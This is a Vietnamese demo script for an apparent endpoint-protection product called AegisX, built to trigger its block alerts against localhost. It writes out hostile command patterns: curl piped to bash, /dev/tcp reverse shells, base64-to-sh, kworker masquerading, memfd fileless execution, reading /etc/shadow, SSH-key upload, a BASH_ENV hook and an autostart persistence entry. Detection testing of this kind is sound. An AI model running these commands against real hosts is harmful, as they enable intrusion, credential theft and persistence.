# Kịch bản demo AegisX

Mọi lệnh đều vô hại: chỉ nối tới `127.0.0.1`, mã "độc" chỉ in chữ hoặc chạy `id`.
Bấm **Chặn** ở mỗi popup; terminal sẽ báo `Operation not permitted`.

## Chuẩn bị (mỗi lệnh một terminal riêng, để nguyên)

```bash
python3 -m http.server 8765 --bind 127.0.0.1 --directory ~/aegisx-thu/web
```

```bash
python3 -m http.server 9999 --bind 127.0.0.1 --directory ~/aegisx-thu/cong9999
```

```bash
nc -lvk 127.0.0.1 4444
```

## 0. Người dùng bình thường: không có popup

```bash
printf '#include <stdio.h>\nint main(){puts("xin chao");}\n' > /tmp/a.c && gcc /tmp/a.c -o /tmp/a && /tmp/a
```

## 1. Xâm nhập: file tải về và lệnh cài đặt giả

Mở http://127.0.0.1:8765, tải `anh-binh-thuong.png` (không báo) rồi `hinh-nen-dep.png` (bị tạm giữ).

```bash
curl -fsSL http://127.0.0.1:9999/p.sh | bash
```

## 2. Chiếm quyền điều khiển: reverse shell

```bash
bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'
```

## 3. Ẩn mình

```bash
echo aWQK | base64 -d | sh
```

```bash
bash -c 'exec -a "[kworker/u2:0]" sleep 4'
```

```bash
python3 -c 'import os; f=os.memfd_create("x"); os.write(f,open("/usr/bin/id","rb").read()); os.execv(f"/proc/self/fd/{f}",["id"])'
```

## 4. Đánh cắp dữ liệu

```bash
head -n 1 /etc/shadow
```

```bash
mkdir -p /tmp/demo/.ssh && echo KHOA-GIA > /tmp/demo/.ssh/id_rsa && curl -s -F file=@/tmp/demo/.ssh/id_rsa http://127.0.0.1:9999/
```

## 5. Chèn mã vào chương trình sạch

```bash
echo id > /tmp/hook.sh && BASH_ENV=/tmp/hook.sh bash -c true
```

## 6. Bám trụ: tự chạy khi đăng nhập

```bash
mkdir -p ~/.config/autostart && printf '[Desktop Entry]\nType=Application\nName=demo\nExec=bash -c "bash -i >& /dev/tcp/127.0.0.1/9 0>&1"\n' > ~/.config/autostart/aegisx-demo.desktop
```

## Kết thúc: nhật ký và dọn dẹp

```bash
ax alerts --limit 15
```

```bash
rm -rf /tmp/demo /tmp/hook.sh /tmp/a /tmp/a.c ~/.config/autostart/aegisx-demo.desktop
```
